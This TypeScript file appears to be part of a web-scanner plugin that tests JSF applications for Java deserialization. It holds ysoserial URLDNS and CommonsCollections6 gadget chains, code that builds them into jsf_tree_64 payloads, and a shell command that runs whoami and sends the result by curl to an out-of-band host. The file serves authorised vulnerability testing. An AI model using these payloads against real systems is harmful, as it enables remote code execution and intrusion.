import { defineCheck, done, Severity, type Finding } from "engine";
import type { Request, RequestSpec } from "caido:utils";

import { keyStrategy } from "../../utils/key";
import { Tags } from "../tags";
import { createOobProvider } from "../../services/oob";
import { pollEventsSince, type OobEvent, type OobProviderFactory } from "../../services/oob/types";
import { FindingsStore } from "../../stores/findings";

// ===========================================================================
// JSF / Java deserialization active triage + OOB proofs (ported from v2.0.x)
// ===========================================================================
//
// Three staged checks reconstructed from the v2.0.x distribution line and
// re-plumbed onto this monorepo's OOB provider (services/oob) instead of the
// v2.0.x SQLite OOB config:
//
//   jsf-deser-active-triage  passive-ish active follow-up: one same-origin GET
//                            to the form page, informational only.
//   jsf-deser-dns-proof      sends a URLDNS gadget in jsf_tree_64 and confirms
//                            server-side deserialization via a unique OOB DNS
//                            callback. No command executed.
//   jsf-deser-rce-proof      explicit opt-in (allowJsfRceProof) AFTER a stored
//                            DNS proof on the same target: sends a CC6 gadget
//                            that runs a fixed `whoami` and exfiltrates only a
//                            DNS-safe output label over OOB.
//
// The ysoserial URLDNS and CC6 templates below are inert serialized blobs; they
// are only ever sent by an explicitly selected active check.

const RICHFACES = /\/faces\/a4j_[0-9.]+\//i;
const JSF_FIELD = /\b(jsf_tree_64|jsf_state_64|javax\.faces\.ViewState)\b/i;
const VIEWSTATE_STATEFUL = /name="javax\.faces\.ViewState"[^>]*value="(?!stateless)[^"]+"/i;

// --- ysoserial gadget templates (placeholder host patched at build time) ---

const JSF_URLDNS_TEMPLATE = "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABc3IADGphdmEubmV0LlVSTJYlNzYa/ORyAwAHSQAIaGFzaENvZGVJAARwb3J0TAAJYXV0aG9yaXR5dAASTGphdmEvbGFuZy9TdHJpbmc7TAAEZmlsZXEAfgADTAAEaG9zdHEAfgADTAAIcHJvdG9jb2xxAH4AA0wAA3JlZnEAfgADeHD//////////3QAIXByb2JlLXBsYWNlaG9sZGVyLmV4YW1wbGUuaW52YWxpZHQAAHEAfgAFdAAEaHR0cHB4dAAoaHR0cDovL3Byb2JlLXBsYWNlaG9sZGVyLmV4YW1wbGUuaW52YWxpZHg=";
const JSF_CC6_TEMPLATE = "rO0ABXNyABFqYXZhLnV0aWwuSGFzaFNldLpEhZWWuLc0AwAAeHB3DAAAAAI/QAAAAAAAAXNyADRvcmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnMua2V5dmFsdWUuVGllZE1hcEVudHJ5iq3SmznBH9sCAAJMAANrZXl0ABJMamF2YS9sYW5nL09iamVjdDtMAANtYXB0AA9MamF2YS91dGlsL01hcDt4cHQAA2Zvb3NyACpvcmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnMubWFwLkxhenlNYXBu5ZSCnnkQlAMAAUwAB2ZhY3Rvcnl0ACxMb3JnL2FwYWNoZS9jb21tb25zL2NvbGxlY3Rpb25zL1RyYW5zZm9ybWVyO3hwc3IAOm9yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9ucy5mdW5jdG9ycy5DaGFpbmVkVHJhbnNmb3JtZXIwx5fsKHqXBAIAAVsADWlUcmFuc2Zvcm1lcnN0AC1bTG9yZy9hcGFjaGUvY29tbW9ucy9jb2xsZWN0aW9ucy9UcmFuc2Zvcm1lcjt4cHVyAC1bTG9yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9ucy5UcmFuc2Zvcm1lcju9Virx2DQYmQIAAHhwAAAABXNyADtvcmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnMuZnVuY3RvcnMuQ29uc3RhbnRUcmFuc2Zvcm1lclh2kBFBArGUAgABTAAJaUNvbnN0YW50cQB+AAN4cHZyABFqYXZhLmxhbmcuUnVudGltZQAAAAAAAAAAAAAAeHBzcgA6b3JnLmFwYWNoZS5jb21tb25zLmNvbGxlY3Rpb25zLmZ1bmN0b3JzLkludm9rZXJUcmFuc2Zvcm1lcofo/2t7fM44AgADWwAFaUFyZ3N0ABNbTGphdmEvbGFuZy9PYmplY3Q7TAALaU1ldGhvZE5hbWV0ABJMamF2YS9sYW5nL1N0cmluZztbAAtpUGFyYW1UeXBlc3QAEltMamF2YS9sYW5nL0NsYXNzO3hwdXIAE1tMamF2YS5sYW5nLk9iamVjdDuQzlifEHMpbAIAAHhwAAAAAnQACmdldFJ1bnRpbWV1cgASW0xqYXZhLmxhbmcuQ2xhc3M7qxbXrsvNWpkCAAB4cAAAAAB0AAlnZXRNZXRob2R1cQB+ABsAAAACdnIAEGphdmEubGFuZy5TdHJpbmeg8KQ4ejuzQgIAAHhwdnEAfgAbc3EAfgATdXEAfgAYAAAAAnB1cQB+ABgAAAAAdAAGaW52b2tldXEAfgAbAAAAAnZyABBqYXZhLmxhbmcuT2JqZWN0AAAAAAAAAAAAAAB4cHZxAH4AGHNxAH4AE3VyABNbTGphdmEubGFuZy5TdHJpbmc7rdJW5+kde0cCAAB4cAAAAAF0AF1zaCAtYyB1PSQod2hvYW1pKTtjdXJsJHtJRlN9LS1tYXgtdGltZSR7SUZTfTUke0lGU31odHRwOi8vJHUucmNlLXBsYWNlaG9sZGVyLmV4YW1wbGUuaW52YWxpZC90AARleGVjdXEAfgAbAAAAAXEAfgAgc3EAfgAPc3IAEWphdmEubGFuZy5JbnRlZ2VyEuKgpPeBhzgCAAFJAAV2YWx1ZXhyABBqYXZhLmxhbmcuTnVtYmVyhqyVHQuU4IsCAAB4cAAAAAFzcgARamF2YS51dGlsLkhhc2hNYXAFB9rBwxZg0QMAAkYACmxvYWRGYWN0b3JJAAl0aHJlc2hvbGR4cD9AAAAAAAAAdwgAAAAQAAAAAHh4eA==";
const JSF_TEMPLATE_HOST = "probe-placeholder.example.invalid";
const JSF_B64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

export function jsfB64Decode(input: string): Uint8Array {
  const clean = String(input).replace(/=+$/, "");
  const output: number[] = [];
  let bits = 0;
  let value = 0;
  for (const char of clean) {
    const digit = JSF_B64.indexOf(char);
    if (digit < 0) throw new Error("Invalid template Base64");
    value = (value << 6) | digit;
    bits += 6;
    if (bits >= 8) {
      bits -= 8;
      output.push((value >>> bits) & 255);
    }
  }
  return Uint8Array.from(output);
}

function jsfB64Encode(bytes: Uint8Array): string {
  let output = "";
  for (let i = 0; i < bytes.length; i += 3) {
    const n = (bytes[i]! << 16) | ((bytes[i + 1] ?? 0) << 8) | (bytes[i + 2] ?? 0);
    output +=
      JSF_B64[(n >>> 18) & 63]! +
      JSF_B64[(n >>> 12) & 63]! +
      (i + 1 < bytes.length ? JSF_B64[(n >>> 6) & 63]! : "=") +
      (i + 2 < bytes.length ? JSF_B64[n & 63]! : "=");
  }
  return output;
}

function jsfAscii(value: string): Uint8Array {
  return Uint8Array.from([...value].map((char) => char.charCodeAt(0)));
}

// Replace a length-prefixed UTF string inside a Java serialized stream, fixing
// the two-byte length prefix. Lengths are big-endian uint16 (short-form UTF).
function jsfReplaceUtf(input: Uint8Array, oldValue: string, nextValue: string): Uint8Array {
  const oldBytes = jsfAscii(oldValue);
  const nextBytes = jsfAscii(nextValue);
  if (nextBytes.length > 65535) throw new Error("Replacement too long");
  let at = -1;
  outer: for (let i = 2; i <= input.length - oldBytes.length; i++) {
    if (input[i - 2]! * 256 + input[i - 1]! !== oldBytes.length) continue;
    for (let j = 0; j < oldBytes.length; j++) if (input[i + j] !== oldBytes[j]) continue outer;
    at = i;
    break;
  }
  if (at < 0) throw new Error("Serialized template field not found");
  const result = new Uint8Array(input.length - oldBytes.length + nextBytes.length);
  result.set(input.subarray(0, at - 2));
  result[at - 2] = nextBytes.length >>> 8;
  result[at - 1] = nextBytes.length & 255;
  result.set(nextBytes, at);
  result.set(input.subarray(at + oldBytes.length), at + nextBytes.length);
  return result;
}

function jsfCrc32(bytes: Uint8Array): number {
  let crc = -1;
  for (const byte of bytes) {
    crc ^= byte;
    for (let bit = 0; bit < 8; bit++) crc = (crc >>> 1) ^ (crc & 1 ? 0xedb88320 : 0);
  }
  return (crc ^ -1) >>> 0;
}

// Wrap bytes in a gzip container using a single stored (uncompressed) DEFLATE
// block — no zlib dependency, valid for any gunzip. jsf_tree_64 is GZIP+Base64.
function jsfGzipStored(bytes: Uint8Array): Uint8Array {
  if (bytes.length > 65535) throw new Error("JSF proof is too large");
  const output = new Uint8Array(10 + 5 + bytes.length + 8);
  output.set([31, 139, 8, 0, 0, 0, 0, 0, 0, 3]);
  const at = 10;
  const size = bytes.length;
  const inverse = ~size & 65535;
  output.set([1, size & 255, size >>> 8, inverse & 255, inverse >>> 8], at);
  output.set(bytes, at + 5);
  const crc = jsfCrc32(bytes);
  const tail = at + 5 + size;
  for (let i = 0; i < 4; i++) {
    output[tail + i] = (crc >>> (8 * i)) & 255;
    output[tail + 4 + i] = (size >>> (8 * i)) & 255;
  }
  return output;
}

function jsfValidHost(host: string): boolean {
  return /^[a-z0-9-]+(?:\.[a-z0-9-]+)+$/.test(host) && host.length <= 180;
}

export function jsfUrlDnsPayload(host: string): string {
  if (!jsfValidHost(host)) throw new Error("Invalid callback host");
  let stream = jsfB64Decode(JSF_URLDNS_TEMPLATE);
  stream = jsfReplaceUtf(stream, `http://${JSF_TEMPLATE_HOST}`, `http://${host}`);
  stream = jsfReplaceUtf(stream, JSF_TEMPLATE_HOST, host);
  return jsfB64Encode(jsfGzipStored(stream));
}

export function jsfRcePayload(host: string): string {
  if (!jsfValidHost(host)) throw new Error("Invalid callback host");
  const original = "sh -c u=$(whoami);curl${IFS}--max-time${IFS}5${IFS}http://$u.rce-placeholder.example.invalid/";
  const command =
    `sh -c u=$(whoami);u=$(printf\${IFS}%s\${IFS}"$u"|tr\${IFS}-cd\${IFS}a-zA-Z0-9-|head\${IFS}-c\${IFS}40);` +
    `test\${IFS}-n\${IFS}"$u"&&curl\${IFS}--max-time\${IFS}5\${IFS}http://${host}/;` +
    `test\${IFS}-n\${IFS}"$u"&&curl\${IFS}--max-time\${IFS}5\${IFS}http://$u.${host}/`;
  const stream = jsfReplaceUtf(jsfB64Decode(JSF_CC6_TEMPLATE), original, command);
  return jsfB64Encode(jsfGzipStored(stream));
}

// Extract the DNS-safe output label from a nonce-bound OOB marker: requires the
// bare marker callback plus a `<label>.<markerHost>` callback near it in time.
export function jsfRceOutput(events: OobEvent[], markerHost: string, since: number): string | undefined {
  const marker = events.find((event) => event.hostname === markerHost && event.createdAt >= since - 5000);
  if (!marker) return undefined;
  const markerAt = marker.createdAt;
  for (const event of events) {
    const host = event.hostname;
    const at = event.createdAt;
    if (at < markerAt - 2000 || at > markerAt + 30000 || !host.endsWith(`.${markerHost}`)) continue;
    const output = host.slice(0, -(markerHost.length + 1));
    if (/^[a-z0-9](?:[a-z0-9-]{0,38}[a-z0-9])?$/.test(output)) return output;
  }
  return undefined;
}

// Replace only the jsf_tree_64 field of a POST body with the gadget payload.
export function jsfProbeSpec(source: Request, payload: string): RequestSpec | undefined {
  if (source.getMethod() !== "POST") return undefined;
  const body = source.getBody()?.toText() ?? "";
  if (!/(^|&)jsf_tree_64=/i.test(body)) return undefined;
  const spec = source.toSpec();
  spec.setBody(body.replace(/(^|&)jsf_tree_64=[^&]*/i, (_whole, prefix: string) => `${prefix}jsf_tree_64=${encodeURIComponent(payload)}`));
  spec.removeHeader("Content-Length");
  return spec;
}

// --- active triage (no OOB, no payload) ------------------------------------

export const jsfDeserActiveTriage = defineCheck<Record<string, never>>(({ step }) => {
  step("inspect-form", async (state, context) => {
    const source = context.target.request;
    const text = `${source.getQuery() ?? ""}\n${source.getBody()?.toText() ?? ""}\n${source.getPath() ?? ""}`;
    if (!JSF_FIELD.test(text) && !RICHFACES.test(text)) return done({ state });
    const spec = source.toSpec();
    spec.setMethod("GET");
    spec.setBody("");
    spec.setQuery("");
    spec.removeHeader("Content-Type");
    spec.removeHeader("Content-Length");
    const referer = source.getHeader("Referer")?.[0];
    if (referer) {
      try {
        const page = new URL(referer, source.getUrl());
        if (page.origin === new URL(source.getUrl()).origin) {
          spec.setPath(page.pathname);
          spec.setQuery(page.search.slice(1));
        }
      } catch {
        /* use the observed request path */
      }
    }
    const result = await context.sdk.requests.send(spec);
    const body = result.response?.getBody()?.toText() ?? "";
    if (!JSF_FIELD.test(body) && !VIEWSTATE_STATEFUL.test(body)) return done({ state });
    return done({
      state,
      findings: [
        {
          name: "JSF state field still exposed on form page",
          description:
            `A bounded GET to the same-origin form page returned HTTP ${result.response?.getCode() ?? "unknown"} and ` +
            `exposed a JSF state field. This confirms the field is still available, but does not prove unsafe ` +
            `deserialization, a gadget chain, DNS callback or command execution.`,
          severity: Severity.INFO,
          validationStatus: "informational",
          correlation: { requestID: source.getId(), locations: [] },
        },
      ],
    });
  });

  return {
    metadata: {
      id: "jsf-deser-active-triage",
      name: "JSF State Active Triage",
      description: "Re-fetches one same-origin JSF form page to verify the state field is still exposed; no DNS or RCE payload",
      type: "active",
      tags: [Tags.DESERIALIZATION, Tags.FRAMEWORK],
      severities: [Severity.INFO],
      aggressivity: { minRequests: 0, maxRequests: 1 },
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({}),
    when: () => true,
  };
});

// --- DNS proof (URLDNS gadget + unique OOB DNS callback) --------------------

export function createJsfDnsProof(providerFactory: OobProviderFactory = createOobProvider) {
  return defineCheck<Record<string, never>>(({ step }) => {
    step("prove-dns", async (state, context) => {
      const oob = context.config.motor!.oob;
      const provider = await providerFactory(oob);
      if (!(await provider.healthCheck(provider.zone))) return done({ state });
      const host = provider.createUniqueHost("jsf", "dns");
      const spec = jsfProbeSpec(context.target.request, jsfUrlDnsPayload(host));
      if (!spec) return done({ state });
      const since = Date.now();
      const sent = await context.sdk.requests.send(spec);
      const events = await pollEventsSince(provider, oob, provider.zone, since - 5000, (event) => event.hostname === host);
      if (events.length === 0) return done({ state });
      return done({
        state,
        findings: [
          {
            name: "JSF Java deserialization DNS callback",
            description:
              `A unique URLDNS Java object in jsf_tree_64 caused a DNS lookup to ${host}. This proves server-side ` +
              `processing of the serialized object for this request. It does not prove command execution.`,
            severity: Severity.MEDIUM,
            validationStatus: "validated",
            correlation: { requestID: sent.request.getId(), locations: [] },
          },
        ],
      });
    });

    return {
      metadata: {
        id: "jsf-deser-dns-proof",
        name: "JSF deserialization DNS proof",
        description: "Optional POST proof using a unique OOB DNS callback; requires a configured OOB zone",
        type: "active",
        tags: [Tags.DESERIALIZATION, Tags.FRAMEWORK],
        severities: [Severity.MEDIUM],
        aggressivity: { minRequests: 0, maxRequests: 1 },
        requiredCapabilities: ["oob"],
      },
      dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
      initState: () => ({}),
      when: () => true,
    };
  });
}

export const jsfDeserDnsProof = createJsfDnsProof();

// --- RCE proof (CC6 whoami, explicit opt-in, after a stored DNS proof) ------

function hasPriorDnsProof(request: Request): boolean {
  const host = String(request.getHost() ?? "").toLowerCase().replace(/\.$/, "");
  const path = request.getPath();
  return FindingsStore.get()
    .getAll()
    .some(
      (finding) =>
        finding.checkID === "jsf-deser-dns-proof" &&
        String(finding.host ?? "").toLowerCase().replace(/\.$/, "") === host &&
        finding.path === path,
    );
}

export function createJsfRceProof(providerFactory: OobProviderFactory = createOobProvider) {
  return defineCheck<Record<string, never>>(({ step }) => {
    step("prove-command", async (state, context) => {
      if (context.config.allowJsfRceProof !== true) return done({ state });
      const source = context.target.request;
      // Require a prior confirmed DNS proof on the same saved target.
      if (!hasPriorDnsProof(source)) return done({ state });
      const oob = context.config.motor!.oob;
      const provider = await providerFactory(oob);
      if (!(await provider.healthCheck(provider.zone))) return done({ state });
      const host = provider.createUniqueHost("rce", "cmd");
      const spec = jsfProbeSpec(source, jsfRcePayload(host));
      if (!spec) return done({ state });
      const since = Date.now();
      const sent = await context.sdk.requests.send(spec);
      const events = await pollEventsSince(
        provider,
        oob,
        provider.zone,
        since - 5000,
        (event) => event.hostname === host || event.hostname.endsWith(`.${host}`),
      );
      const output = jsfRceOutput(events, host, since);
      if (!output) return done({ state });
      return done({
        state,
        findings: [
          {
            name: "JSF Java deserialization command execution",
            description:
              `After a prior DNS proof on this same saved request, a CommonsCollections6 gadget ran the fixed ` +
              `\`whoami\` command. The OOB service observed a nonce-bound marker and the DNS-safe output label ` +
              `**${output}**. Only an identity label was exfiltrated; no arbitrary command output is retrieved.`,
            severity: Severity.CRITICAL,
            validationStatus: "exploitable",
            correlation: { requestID: sent.request.getId(), locations: [] },
          },
        ],
      });
    });

    return {
      metadata: {
        id: "jsf-deser-rce-proof",
        name: "JSF deserialization RCE proof (CC6)",
        description: "Explicit opt-in after a confirmed DNS proof on the same saved request; runs a fixed whoami and checks a nonce-bound OOB output label",
        type: "active",
        tags: [Tags.DESERIALIZATION, Tags.RCE],
        severities: [Severity.CRITICAL],
        aggressivity: { minRequests: 0, maxRequests: 1 },
        requiredCapabilities: ["oob"],
      },
      dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
      initState: () => ({}),
      when: () => true,
    };
  });
}

export const jsfDeserRceProof = createJsfRceProof();
